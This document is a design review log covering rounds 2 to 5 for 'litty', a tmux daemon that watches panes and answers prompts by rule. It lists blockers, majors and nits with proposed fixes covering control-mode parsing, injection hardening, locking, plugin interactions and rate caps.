    *   **Flag and bell.** `flag_window` sets `@litty_attention` and writes BEL to the source pane's `#{pane_tty}`. The spike checks that this sets `window_bell_flag`.
    *   **Expiry.** Requests expire after 30 min, which is audited. The flag clears when no request for that window remains.

## Majors

### [R2-5] With `pause-after`, all output arrives as `%extended-output` [codebase 4, readiness N5] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Everywhere the design says `%output`, it means `%output` or `%extended-output`. The payload starts after the ` : ` separator. `idle_seconds` counts from either message.

### [R2-6] Command-list replies come as N blocks; captured text inside a block can forge `%end` [codebase 3, readiness M3] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Replies are matched in FIFO order, and a command list with N commands produces N blocks.
    *   The seed list is `refresh-client -A <pane>:continue ; display-message -p -t <pane> '<H>\t<W>\t<cx>\t<cy>\t<alt>' ; capture-pane -p -e -t <pane>`.
    *   The reader takes **exactly H lines** of the capture block as data, whatever they contain, then expects `%end`. A pane row therefore cannot forge `%end`.
    *   The spike checks that `capture-pane -p` prints exactly `pane_height` lines. If it does not, the fallback is pause, then a separate-process capture, then continue. That fallback loses the few milliseconds of output between the capture and the continue, and the Risks section says so.

### [R2-7] Answer rules can be bypassed with `keys(["y"])` or `keys(["Enter"])` [critic M2, codebase 13] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `answer` gets an optional `key` argument (a single character), sent instead of the digit after the same checks. This covers menus that use `y`, `a` and similar.
    *   `keys` is limited to a fixed set: `C-c C-d C-z C-l C-u Escape Up Down Left Right PageUp PageDown Tab BTab`.
    *   Enter, `C-m`, `C-j`, printable characters and anything with a leading `-` fail to load.

### [R2-8] The Jev excerpt is empty on idle ticks [critic M3, readiness M9] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** The excerpt is always the last 16 KiB of `screen`, whatever the `input` setting.

### [R2-9] Arming takes its snapshot too early and is limited by the episode cap [critic M4, readiness M6] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Arming keeps a separate per-pane **suppression set** of row texts, not episodes, so it has no 256 cap.
    *   It is taken when the 5-second quiet period ends, and `TakeChanged` is drained at the same moment.
    *   A match whose anchor row is in the set is skipped.
    *   A row leaves the set when its text is gone from the screen.
    *   The program is resolved before `Eval`.
    *   Test: a program change, then a history redraw, then quiet, then no actions.

### [R2-10] "One action per prompt" is not enforced across rules; there is no API for recording results [readiness M7] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Any send result consumes the **anchor** for every send rule in that pane, not just the rule that sent.
    *   `uncertain` also stops further rules.
    *   `Engine.Record(decision, result, typedText)` consumes episodes, advances cooldowns and rate counters, and fills the echo memory.
    *   `Eval` takes a callback, `Eval(ev, ask, func(Decision) (stop bool))`, so lower rules, and their Jev calls, are not evaluated after a stop.

### [R2-11] `has_keyword` semantics [critic N6, readiness M8, codebase 15] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `has_keyword` is true if **any** phrase occurs, ignoring case.
    *   A boundary is required only at an end of the phrase that is a word character, as `(^|\W)` before and `(\W|$)` after.
    *   So `"Do you want to proceed?"` matches.

### [R2-12] CUJ 2 promises a warning when a different command is shown; fixtures are single snapshots [readiness M10] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **CUJ 2.** In the different-command case the rule does not match, so nothing is sent. The pack's "approval waiting" rule flags the window and shows a `source` popup. The other CUJ 2 cases reach the gate.
    *   **Fixture JSON** gains:
        *   `idle_seconds`, `project`, `session` and `window`;
        *   an optional `capture` block with `screen`, `cursor_row` and `command`, used by `Check` in place of the trigger snapshot. This makes `condition_changed` and `program_changed` testable.

### [R2-13] Popup kinds, the CLI and `litty programs` disagree [codebase 9, readiness M11] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Kinds to subcommands:** `view` → `litty view --req`; `warn` → `litty warn --req`; `popup` → `litty warn --plain --req`; `run` (show popup) → `litty run-exec --req`.
    *   **Programs list.** The binding becomes `display-popup -E 'litty programs'`. Choosing a program `exec`s the nested attach inside the same popup.
    *   The CLI table is updated to match.

### [R2-14] Run requests: storage, window naming, and `-c` format injection [readiness M12, M13] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Run requests live in `RUNDIR/runs/<id>.json` and are never expired.
    *   The window is created with `new-window -d -n litty-<id> -t _litty: 'litty run-exec --req <id>'`, with **no `-c`**. `run-exec` changes into the recorded folder itself.
    *   `show` defaults to `popup`.
    *   `_litty` is created only when the first background run needs it, and it is never watched by a control client.

### [R2-15] `set-buffer` argv can lose a trailing `;`; multi-line `type`; leaked buffers [readiness M14, codebase 14, critic N1] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Text is loaded with `load-buffer -b <buf> -`, with the text on stdin.
    *   `type` text containing a newline is refused (`multiline`).
    *   The else branch of the atomic check also runs `delete-buffer -b <buf>`.

### [R2-16] The lock probe races the daemon; `run-shell` output; no log file [codebase 5, 8, readiness M16, N3] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Lock.** `status` probes with a non-blocking *exclusive* flock and releases it at once. The daemon retries its lock 5 times, 200 ms apart. The lock name hashes `#{socket_path}`. A missing lock file means `off`.
    *   **Logs.** The daemon writes only to `STATEDIR/daemon.log`.
    *   **Snippet.** It runs `run-shell -b 'litty daemon >/dev/null 2>&1; true'`.
    *   **UTF-8 marker.** A stale `no-utf8` file is removed when the UTF-8 check passes.

### [R2-17] The control clients make the theme's pairing mark always show [codebase 7] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** In `tmux_conf_theme_status_right`, replace `#{pairing}` with `#{?#{e|>:#{session_attached},2},⚇ ,}`. Each session has exactly one engine control client, so the mark shows only when two or more people are attached. No information is lost.

### [R2-18] The `_litty` session breaks resurrect restores and shows in lists [codebase 6, zoom-out 4, critic N9, readiness N10] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Lazy creation (R2-14) means `_litty` does not exist at boot, so resurrect's restore-from-scratch check is unaffected.
    *   The daemon waits for the first session by polling `list-sessions` every second. It no longer needs `_litty` for that.
    *   Risks section: `_litty` appears in `choose-tree` once a background program has run, and resurrect saves it. `litty programs` ignores windows without a matching run file.

### [R2-19] Configuration and the secret come from different environments [critic M8, readiness N14, codebase N10] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Config file.** `~/.config/litty/config` (mode 0600) holds `jev_model=` and `jev_key_file=`. The CLI and the daemon both read it; `TYPESAFE_API_KEY` is the fallback.
    *   **Reload.** `litty reload` sends SIGHUP, waits up to 3 s for `STATEDIR/reload.result` written by the daemon, and prints it.
    *   **Install.** `litty install` writes the absolute binary path into the snippet, which is embedded with `go:embed`.
    *   Goal 7's wording is updated to match.

### [R2-20] Seed fidelity and resize [critic N5, readiness M5, N6, codebase N6] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   CRLF goes only *between* rows.
    *   Every size change of an owned pane triggers a reseed, using the visible layout from `%layout-change`.
    *   Risks: a seeded alternate-screen pane has an empty main screen until the program redraws it, and seeded rows carry no wrap flags.

### [R2-21] `ps -A` on every event [zoom-out 2, critic M1, readiness M2] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Closed by R2-3: resolution runs only on subscription changes. Pane facts come from the subscription values, plus one `list-panes -a -F` at start and after `%sessions-changed`. `pane.session` and `pane.window` are tmux IDs.

### [R2-22] `Snapshot` is undefined; `Capture` lacks fields; rule text vs gate text [readiness M1, M4] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `Snapshot{Rows []string; CursorX, CursorY int; InMode, InputOff, Synchronized, Paused bool; Command, Path string; PanePID int}`.
    *   `Capture`'s format adds `#{pane_pid}` and `#{@litty_paused}`, separated by real tabs.
    *   The gate works on unjoined rows. A pattern that crosses an autowrapped row fails safe with `condition_changed`, and Risks says so.

### [R2-23] Viewers that exit at once [readiness M15] and the `LESSOPEN` shell [critic N2] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** `mermaid-ascii` output is piped into `less -R`, and `delta` runs with `--paging=always`. `LESSOPEN` and `LESSCLOSE` are unset for every viewer.

### [R2-24] Phases, file list and spike fallbacks [readiness M17, M18, codebase 16, 17, critic N7] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Phases:**
        *   `main.go` is created in phase 1, and each phase adds its subcommands.
        *   The gate queues warnings through a `Warner` interface, stubbed in phase 3.
        *   Popup and view tests move to phase 4, and run tests to phase 6.
        *   `jev_test.go` is added to file 17's list.
        *   A daemon integration test is added.
    *   **Stream fixtures** record the pane size and start from `clear` in a fresh pane.
    *   **Spike fallbacks:**

        | If the spike finds | Fallback |
        |---|---|
        | `client_activity` moves on output | The typing wait is dropped. The `type` check (empty input line) is the only guard. |
        | No `#{pane_id}` in `list-clients` | Run `display -p -c <client> '#{pane_id}'` for each client. |
        | The cel-go residual does not work | Evaluate `llm` calls only in top-level `A && llm` and `A || llm` forms. Any other use fails to load. |
        | `#{C:}` matches whole lines only | Wrap the anchor in `*…*`. |

### [R2-25] Rule-file token rules [readiness M19] - Major

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `STRING` is double-quoted, with Go escapes.
    *   `NUMBER` is `-?\d+(\.\d+)?`.
    *   `DURATION` is a number immediately followed by `ns|us|ms|s|m|h`.
    *   `BOOL` is `true` or `false`.
    *   `NAME` is `[A-Za-z_][A-Za-z0-9_]*`.
    *   The body scanner skips `//` comments to the end of the line, and backslash escapes inside strings.

## Nits

| # | Finding | Suggestion |
|---|---|---|
| R2-26 | The `!` flag looks the same as the bell flag (critic, readiness, codebase) | PROPOSE FIX: use the marker `⚑` instead. |
| R2-27 | Escape closes the warning popup (critic N4) | PROPOSE FIX: the warning closes on `q` only. |
| R2-28 | Echo detection uses "equals" (readiness N2) | PROPOSE FIX: use containment instead. |
| R2-29 | UTF-8 locale match; per-rune sanitizer; real tabs in `-F`; `client_activity` has one-second resolution | PROPOSE FIX: all four. |
| R2-30 | `~/.tmux.conf.local` insertion point | PROPOSE FIX: insert above line 510 (`# EOF`). |
| R2-31 | Jev policy carry-over is unspecific; FULL-SPEC's "zero classifier-authorized operations" release gate | PROPOSE FIX: list OBS-04 to OBS-07 exactly. State that the release gate does not apply: CUJ 4 lets `llm()` authorize Ctrl-C, per the author's decisions 3 and 20. |
| R2-32 | Audit writes through a channel (zoom-out 5) | PROPOSE FIX: write synchronously with `O_APPEND`. |
| R2-33 | Pack check runs twice (zoom-out 7) | PROPOSE FIX: keep only `go test`. |
| R2-34 | Line 162 wording about captures (zoom-out 6) | PROPOSE FIX: say "seed captures". |
| R2-35 | `run-exec` exit bookkeeping instead of `remain-on-exit` (zoom-out 3) | CONTEST: `remain-on-exit` is a window option, and it can only be set after `new-window` has already started the program. A program that exits immediately loses its exit status. The ten-line wait in `run-exec` has no race. |
| R2-36 | An `/artifacts` line repeated while the first copy is still on screen never reopens (readiness N13) | DECLINE: a second identical line while the first is visible cannot be told apart from a redraw. Printing a new path, or the old line scrolling away, opens it again. |
| R2-37 | Owner handoff when the owning session closes (critic M7, codebase N10) | PROPOSE FIX: when the owning client exits, the next client that reports the pane takes ownership, and the pane is reseeded. |
| R2-38 | `run` details (readiness N8) | PROPOSE FIX: the working folder is the pane's cwd. A "non-literal argument" is any `argv` element whose AST node is not a string literal. |

# Round 3

Status: resolved (round 3: all items applied by auto accept)

Reviewers (all completed): egm-design, egm-implementation-readiness, egm-codebase-details, egm-zoom-out.
Round result: **not clean**. There are 2 Blockers and 24 Majors after deduplication. Settled items (decision 4, not a git repo, R2-35, R2-36) were not raised again.

Every item below is **PROPOSE FIX** unless marked otherwise. "Sources" names the reviewer findings merged into each item: DC = design critic, IR = implementation readiness, CD = codebase details, ZO = zoom-out.

## Blockers

### R3-1. Re-arming hides the first prompt of a newly started program (DC1, DC10)
**Problem.** A program change disarms the pane until 5 s of quiet, and then every row on screen is suppressed. `apt [Y/n]`, `ssh` host-key questions, and an agent started with a task all go quiet *at* their prompt. That prompt is therefore suppressed: it is never answered and never flagged. Reseeds and resizes also change row text, so previously suppressed or consumed rows fire again.

**Proposed edit.**
- Arming keeps its 5 s quiet period. The suppression set now excludes the **live region**, which runs from `max(0, T − P)` to the bottom row:
  - T is the first row of the option run that `gate` would find at the cursor. If there is none, T is the cursor row.
  - P is the largest `prompt_rows` among the loaded rules.
- Replayed history above the live input stays suppressed (CUJ 5). A prompt waiting at the cursor is answerable after 5 s.
- `TakeChanged` is drained after every `Seed`. A size change re-arms the pane the same way.
- New fixtures:
  - a new program prompts within 5 s → answered;
  - a restored agent replays an `/artifacts` line → nothing happens;
  - a resize → nothing happens.

### R3-2. The rule file's location, pack loading and config ownership are undefined (IR B1, DC6)
**Proposed edit.**
- **Rules location.** Rules are loaded from `~/.config/litty/rules/*.rules`:
  - files are read in lexical order;
  - priority is global across files;
  - ties go by file order, then by line.
- **Packs.** `litty install` copies `packs/*.rules` into that folder only when a file of the same name is absent, and never overwrites one.
- **Agent-writable rules.** The loader refuses any rule file whose real path lies inside a current pane's `pane.project`.
- **Missing files.**
  - A missing rules folder means zero rules: the daemon runs and the status shows `on`.
  - A missing config means rules that use `llm` fail to load.
- **New file `internal/config/config.go`.** It owns `Config` (parsing of `~/.config/litty/config`), `RUNDIR`, `STATEDIR` and the rules path. `RUNDIR` is `/run/user/<uid>/litty` if `/run/user/<uid>` exists, otherwise `~/.local/state/litty/run`. This does not depend on environment variables, so the CLI and the daemon always agree (CD10).

## Majors

| ID | Sources | Issue | Proposed edit |
|---|---|---|---|
| R3-3 | IR M5, DC2, CD3 | `#{C:}` returns the first match from the top. A short `type` anchor (`> `) matches an earlier row, so every `type` fails the atomic check. | `Check` simulates the sanitized anchor search on the capture and refuses with `anchor_not_first` if an earlier row matches. `type`, and `keys` with `cursor_line`, drop the `#{C:}` term and pin `cursor_y` only. New spike row: which match does `C` return. |
| R3-4 | IR M4, DC3, ZO8 | The post-send check is defined only for `answer`. | `answer`: re-check at 300 ms, 1 s and 2 s; the result is `uncertain` only if the block is still there at all three. `type`: `sent` if the cursor row or the screen changed by 2 s, otherwise `uncertain`. `keys`: always `sent`. |
| R3-5 | ZO1, ZO2, IR M2, DC9, CD8 | Popup bodies don't know their client, and the PID-file and signal machinery is heavier than needed. | Before running `display-popup`, the daemon writes `client` into the request file (atomic rename). The daemon runs `display-popup` in a goroutine, and that process's exit means the popup ended. The body creates `RUNDIR/req/<id>.started` when it starts; an exit without that marker puts the request back in the queue. PID files and SIGUSR1 are removed. Spike fallback, if `display-popup` returns at once: poll until the `.started` marker is gone. |
| R3-6 | ZO3, IR M6, IR N3, IR N4 | `gate.Check` is called pure but runs `ps`. | `Snapshot` gains `Command`, `Project` and `UTF8OK`, filled by `Send` (a fresh `tmux.Command` and `Project` lookup, plus the no-utf8 file) and by fixtures. `project_changed` compares `Project(snap.Path)` with the event's `pane.project`. The NFR is updated: `ps` also runs once per guarded send. |
| R3-7 | ZO4 | `litty programs` runs tmux inside tmux. | Choosing a program runs `switch-client -c $LITTY_CLIENT -t _litty:litty-<id>`. The binding passes `-e LITTY_CLIENT=#{client_name}`; the spike checks that the format is expanded. The person returns with `switch-client -l`. The nested-client special case is removed. |
| R3-8 | IR M3 | `run-exec` has two roles and two input files. | One ID, and a run file always written. A popup request has the payload `{"run_id": <id>}`. `run-exec --req <id>` is the popup body; `run-exec --window <id>` runs in a `_litty` window. Both read `runs/<id>.json`. |
| R3-9 | IR M7 | A match on output with no hits has no anchor. | Its episode key is rule + pane + `cond`; the episode closes when the condition is false on a later event. `answer` with no hit inside the block is refused with `no_anchor`. |
| R3-10 | IR M8 | Jev calls have no rate cap. | Cap: 6 calls per rule per pane per 10 min; above it the result is `abstain:rate`. New named constant and test. |
| R3-11 | IR M9, DC8 | No control client → the daemon is blind. The server exits → the daemon keeps the lock. | With no control client, poll `list-sessions` (excluding `_litty`) every 1 s. If `list-sessions` fails, exit 0, which releases the lock. Integration test: `kill-server` → `litty:off`. |
| R3-12 | IR M1 | Signals go to a possibly stale PID. | `reload` signals only if a non-blocking flock fails (meaning a daemon holds the lock). Otherwise it prints `litty:off` and exits 1. |
| R3-13 | DC4 | Enter cannot be sent at a prompt. | `answer` gains `confirm` (bool): send the key, then Enter, in the same `if-shell`. Goal 3 wording is aligned. |
| R3-14 | DC5 | `menu_open` checks the wrong side of the cursor. | `type` is refused with `menu_open` whenever the `answer` block finder would find a prompt block at the cursor. New fixture: input line below a menu. |
| R3-15 | DC7 | Control clients satisfy tmux-assistant-resurrect's `wait_for_session_client`, so restored agents start before any terminal is attached. | New file 27 modifies `~/.tmux/plugins/tmux-assistant-resurrect/scripts/restore-assistant-sessions.sh` so its `list-clients` call adds `-f '#{?client_control_mode,0,1}'`. Recorded in Risks, including that a plugin update would overwrite the change. |
| R3-16 | DC11 | Prompt injection into `llm()` is not in Risks. | Risks entry. Guidance: combine `llm()` with a deterministic anchor in send rules. Adversarial Jev fixtures. |
| R3-17 | DC12 | The CUJ 1 example rule approves multi-line commands. | The example extracts the whole command region and compares it to exactly `git status`. Gate fixture: a two-row command → refused. |
| R3-18 | CD1 | The control-mode `attach` without `-E` rewrites the session environment (DISPLAY, SSH_AUTH_SOCK, …). | `attach -E -f ignore-size,pause-after=10 -t <session_id>`. |
| R3-19 | CD2 | Free-text paths and commands in the subscription and `list-panes` lines can break or forge control lines. | Those channels carry only IDs, `pane_pid` and `#{s/[^ -~]/?/:…}`-sanitized change tokens. Exact cwd and command come from a separate-process `display-message -p`; output that isn't exactly one line with N fields makes the facts unknown, and send rules don't apply. Spike: the `s/` regex form. |
| R3-20 | CD4, DC20 | Seed framing: H is unknown in time; `%error` part-way through a list; unsolicited blocks. | The three seed commands are written as three separate lines (one block each). H is taken from block 2's reply before block 3 is read. Blocks that arrive before the first command sent are skipped. The spike confirms the block count after `attach`. |
| R3-21 | CD5 | The engine's own BEL becomes `%output` (idle, episodes, arming). | Keep the BEL. The reader drops a `%output` payload that is exactly `\007` within 1 s of an engine BEL to that pane. `#{pane_tty}` comes from a separate-process `display-message`. Risks: a BEL could cut short an unfinished OSC sequence. |
| R3-22 | CD6, DC17 | `pane.command` lags a program start by up to 1 s. | On each event build, compare the pane's current `tpgid` (Linux: `/proc/<pane_pid>/stat` field 8; macOS: `ps`) with the cached one. If it changed, resolve the command again and re-arm (R3-1). |
| R3-23 | ZO6, DC14, CD7, IR N6 | The status line uses a bare `litty`. | Use the absolute path. `litty install` prints the exact status-line insert. |
| R3-24 | CD9 | The popup test expects delivery at once, but `Queue()` never triggers delivery. | `Queue()` calls `deliver()`. |
| R3-25 | ZO7, IR N6 | The pairing mark is wrong when the daemon is off. | The daemon sets the session option `@litty_cc 1` on attach and clears it on exit; any left over is cleared when the next daemon starts. The format becomes `#{?#{e|>:#{session_attached},#{?@litty_cc,2,1}},⚇ ,}`. |
| R3-26 | DC16 | CUJ 2 gives two popups for one prompt. | `refused:*` stops lower rules (the warning already flags the window). |

## Nits (all PROPOSE FIX)

| ID | Sources | Proposed edit |
|---|---|---|
| R3-27 | ZO5, IR N2 | `litty reload` only signals; the daemon's `reload.result` is the single validation. Names aligned on `Engine.Load`. |
| R3-28 | ZO9 | Gate fixtures move to `fixtures/_gate/`. Pack fixtures stay in `fixtures/<agent>/<version>/`, mapped by the pack file name. |
| R3-29 | IR N1 | The gate re-check binds `screen` = capture text, `new_lines` = block text, and `pane` from the Snapshot. |
| R3-30 | IR N5, CD11 | Snippet insert after `.tmux.conf.local` line 449. |
| R3-31 | IR N7 | Fixtures for `input_off`, `paused`, `no_utf8`, `project_changed`, `no_prompt`, `label_not_found`, `label_ambiguous`, `no_anchor`, `anchor_not_first`, `typing_timeout`, `atomic_check` and `uncertain`. Tests for `cmd/litty` status, reload and install. |
| R3-32 | CD13, IR | `Open` takes the session ID `$N`. |
| R3-33 | CD17, IR | `install` refuses a binary path outside `[A-Za-z0-9/._-]`. |
| R3-34 | DC13 | `llm` and `llm_choice` in action arguments fail to load. |
| R3-35 | DC15 | `would_*` counts as a stop result. `dry_run` skips the typing wait. |
| R3-36 | DC18 | Alternatives I and J cite "author's choice in the drafting session, 2026-12-06". |
| R3-37 | DC19, CD15 | At start, the daemon marks run files whose window is gone as `lost`. |
| R3-38 | CD10 | `set-option -g @litty_paused 1` / `show-options -gqv`. Lock path from `display -p '#{socket_path}'`. |
| R3-39 | CD12 | `list-panes -a -F` includes `#{pane_id}` and skips `_litty`. |
| R3-40 | CD14 | The warning closes on Esc or `q` (brief finding 6). |
| R3-41 | CD16 | Risks: with control clients attached, plain `tmux attach` no longer prefers an unattached session. |

# Round 4

Status: resolved (round 4: all items applied; user chose apply + round 5)

Reviewers (all completed): egm-design, egm-implementation-readiness, egm-codebase-details, egm-zoom-out.
Round result: **not clean**. After deduplication there are 3 Blockers, 18 Majors and about 20 Nits.

**Churn:** R4-1 sits at the scope of the R3-2 fix (the project check added in round 3), and reverting part of that fix resolves it.

Sources: DC = design critic, IR = implementation readiness, CD = codebase details, ZO = zoom-out. Every item is **PROPOSE FIX**.

## Blockers

| ID | Sources | Issue | Proposed edit |
|---|---|---|---|
| R4-1 | ZO1, IR2, DC7 | The load-time "rule file inside a project" check refuses all rules when any pane sits in `~`, and never sees panes that appear after the load. | Remove the check from `Engine.Load`, along with its `projects` parameter. `gate.Check` refuses a send with `rules_in_project` when the deciding rule's file lies inside that pane's `pane.project`. |
| R4-2 | IR1 | Import cycle: `rules` → `gate` → `rules`. | New package `internal/fixture` holds the fixture loader, the `litty test` runner and the pack test (files 11 and 23 move there). |
| R4-3 | CD1 | tmux-continuum counts processes whose command starts with `tmux`. The daemon's tmux children make it skip the restore and never enable auto-save. | Every tmux child is started with `argv[0] = litty-tmux` (`exec.Cmd.Args[0]`). Integration test: continuum restores while the daemon runs. |

## Majors

| ID | Sources | Issue | Proposed edit |
|---|---|---|---|
| R4-4 | DC1 | The atomic check pins only the topmost hit row, which can be a generic header. | Hit rows are the rows of the capture group for `extract`, otherwise of the whole match. The atomic check has one `#{C:}` term per hit row inside the block, and `anchor_not_first` applies to each. |
| R4-5 | DC2 | "One action per prompt" is keyed on anchor text, not on the prompt. | After `sent` or `uncertain`, every send to the pane is blocked until a settled screen no longer shows that block (block identity = hash of its rows). |
| R4-6 | DC3, IR8, DC9 | `[Y/n]` and other non-numbered prompts can't be answered with `answer`. `type` can answer them without any prompt checks. The fixed option regex also captures a right border. | New rule option `option_line`: an RE2 pattern applied find-all per row, with groups `key` and `label` (label defaults to key). The default pattern drops trailing `│`, `|` and spaces. `type` refuses text of one or two alphanumeric characters (`short_reply`). |
| R4-7 | DC4 | A prompt in the live region at arming time is never evaluated. | Arming emits one synthetic event whose `new_lines` is the live-region rows. |
| R4-8 | DC5, IR6 | Scrolled-off rows come back in `new_lines` and fire again. `TakeChanged` loses the row map. The spike compares joined rows with an unjoined capture. | `TakeChanged() (text string, rowMap []int)` includes only rows that scrolled off while unread. Eval runs before episodes close for the same settle. `Text()` returns unjoined rows; `JoinedText()` is for CEL. |
| R4-9 | CD2, DC6 | `_litty` becomes the session a plain `tmux attach` picks, and it keeps the server alive. | The daemon attaches an ignored control client to `_litty` too. `_litty` is killed when its last `litty-*` window closes. |
| R4-10 | CD3 | The bell echo filter only covers `%output`, but with `pause-after` tmux sends `%extended-output`. | The filter applies to either form. |
| R4-11 | CD4 | `answer.key` accepts any character, unquoted (`~`, `;`, `#`). | `key` must match `[A-Za-z0-9]`. |
| R4-12 | CD5 | `%session-changed` isn't handled; resurrect's `switch-client` can move a control client. | On `%session-changed`, close that client and reopen one to its original session, which reseeds its panes. |
| R4-13 | CD6 | `deliver()` busy-loops while a client shows another popup. | A client whose popup did not open is skipped until the next tick or client event. |
| R4-14 | ZO2, IR11, DC14 | Arming waits for full quiet, so an animated prompt never arms. | Arm when no row outside the live region has changed for 5 s. New spike question about agents going quiet at a prompt. |
| R4-15 | IR3 | Phases depend on later work. | Phase 1 `install` writes the snippet only, and phase 5 adds the pack copy. `litty test` moves to phase 3. |
| R4-16 | IR4 | Per-user state is shared by per-server daemons, and tests touch the real setup. | `no-utf8`, `reload.result`, `req/` and `runs/` go under `RUNDIR/<socket hash>/` and `STATEDIR/<socket hash>/`. `LITTY_TEST_ROOT` (tests only) relocates every path. |
| R4-17 | IR5 | Raw key reading isn't covered by the dependency rule. | Add `golang.org/x/term` (MakeRaw/Restore). Input is flushed after the 500 ms ignore window. |
| R4-18 | IR7 | No component owns the stale-answer check. | The daemon's `emit` re-reads the pane's latest screen for decisions with model answers. If the anchor row is gone, or an `idle` pane is no longer idle, it drops the decision and audits `stale`. New test. |
| R4-19 | IR9, DC8 | Rate caps cover sends only; popups and `run` are unbounded. | The caps apply to every action. The popup queue is capped at 50; the oldest is dropped and audited. |
| R4-20 | IR10 | `litty test` has no results for non-send actions and `dry_run`. | Results are `sent` (Check passed), `refused:<r>`, `would_<action>`, `queued` (popup/view) and `started` (run), with no effects. |
| R4-21 | DC10 | `BTab` and `Tab` in `keys` can cycle an agent's permission mode. | Remove both from the allowed set. |

## Nits (PROPOSE FIX)

- **ZO3, IR18, CD10.** At start, delete `req/*`. Run files are deleted when their window is gone, and the lost check applies only to background runs. The Overview lists every file the engine keeps.
- **ZO4.** The `display-popup` polling fallback and its constants stay only as the Open Questions line.
- **ZO5.** State that macOS is untested until a machine is available. Unit tests cover the `ps` paths.
- **IR12.** Only the daemon calls `Engine.Record`.
- **IR13.** The gate re-check takes `pane.id`, `pane.session`, `pane.window` and `pane.idle_seconds` from the original event.
- **IR14, CD8, DC17.** Insert the snippet after line 454, before `# -- tpm`.
- **IR15.** Spell out the exact `if-shell` argv (commands joined with ` ; ` inside one argv element).
- **IR16.** Fixture `llm` key = question text; value = bool or string.
- **IR17.**
  - A view refusal shows its message until a key is pressed.
  - `q` leaves the folder list.
  - Closing a viewer returns to the list.
  - Hidden entries are listed, sorted by name.
  - `~` is not expanded.
- **IR19, CD15.** With no `$TMUX` and no override, use the default socket. If `socket_path` fails, `status` and `reload` print `litty:off`.
- **IR20.** Spike question: does tmux's fnmatch match `?` per character? Fallback: one `*` per non-ASCII run.
- **IR21.** Define the `Warner`, `LLM` and `Event` types and the warning texts.
- **CD7.** The plugin wait is best effort: once per session, up to 5 s.
- **CD9.** The CUJ 3 program name is "the name measured in the spike".
- **CD11.**
  - `_litty` creation is serialized by a daemon mutex, with `new-window` as the fallback.
  - Targets use the `=` exact-match prefix.
- **CD12.**
  - Parse `/proc/<pid>/stat` after the last `)`.
  - If the cmdline is unreadable, use `pane_current_command`.
- **CD13.** The performance NFR wording becomes "`/proc` on Linux, `ps` on macOS".
- **CD14.** One permission rule: no group or other write bit.
- **DC11.** After a refusal warning, the pack's "approval waiting" rule is blocked by the R4-5 block lock.
- **DC12.** All three seed lines go in one write. A missing `%end` after H lines closes and reopens the connection.
- **DC13.** The node launcher uses the package name under `node_modules`, and skips option values.
- **DC15.** `type` refuses all C0 control characters.
- **DC16.** `LoadBuffer` runs before `Capture`.
- **DC18.** Name a Go fnmatch with tmux semantics (`/` not special).
- **DC19.** Packs use `confirm` only where the digit alone doesn't commit the answer.
- **DC20.** Recommend `jev_key_file` only, and document the exposure of `TYPESAFE_API_KEY`.
- **DC21.** A crash leaves `@litty_cc` set until the next start: documented.

# Round 5 (cap)

Status: resolved. The round 5 fixes were applied, R5-1 is now a spike Open Question with a fallback (file 29), and R5-12 is contested. The author accepted the design at the cap on 2026-12-07 and moved on to the build.

Reviewers (all completed): egm-design, egm-implementation-readiness, egm-codebase-details, egm-zoom-out.
Round result: **not clean**. After deduplication there are 1 Blocker, 11 Majors and about 20 Nits. This is the last round under the 5-round cap.

Sources: DC = design critic, IR = implementation readiness, CD = codebase details, ZO = zoom-out.

**User decisions recorded during this round (2026-12-07):**
- **`Tab` and `BTab` restored** to the `keys` set. Removing them (R4-21) took away a capability without the author's yes. Decision 13 says rules decide. Applied.
- **`glow` is installed** at `~/go/bin/glow`, and so is `pdftotext`. `litty view` also searches `~/go/bin` and `~/.local/bin`. Applied.
- ZO9's claim that the folder is a git repository was checked and is wrong (`git rev-parse` fails), so no change.

## Blocker

| ID | Sources | Issue | Proposed edit |
|---|---|---|---|
| R5-1 | IR1, CD4 | tmux-resurrect and tmux-continuum run commands without `-c`, and these can resolve to an engine control client. `restore.sh:208-237` would switch the wrong client. `handle_session_0` (`restore.sh:277-284`) could kill session 0 under the person's terminal at boot. `save.sh:218` could record the control client's session as the saved state. | New Open Question, tested in the spike by running a resurrect save and a continuum restore with the daemon attached: "Does a command run without `-c` ever resolve to a litty control client?" Fallback: file 29 patches resurrect's `save.sh` and `restore.sh` so these calls pass `-c` with the most recently active non-control client, as file 28 does for assistant-resurrect. Add a Risks entry. |

## Majors

| ID | Sources | Issue | Proposed edit |
|---|---|---|---|
| R5-2 | ZO1, IR2 | Two locks (consumed anchor and block lock) with different lifetimes. A timer redraw or a resize ends the block lock, so a second popup appears, or an `uncertain` send is repeated. | Merge them into one lock per pane. It holds the block rows and the anchor, compared after stripping box-drawing characters and runs of spaces. It closes only when the normalized anchor row leaves the settled screen, and it survives disarm and reseed. |
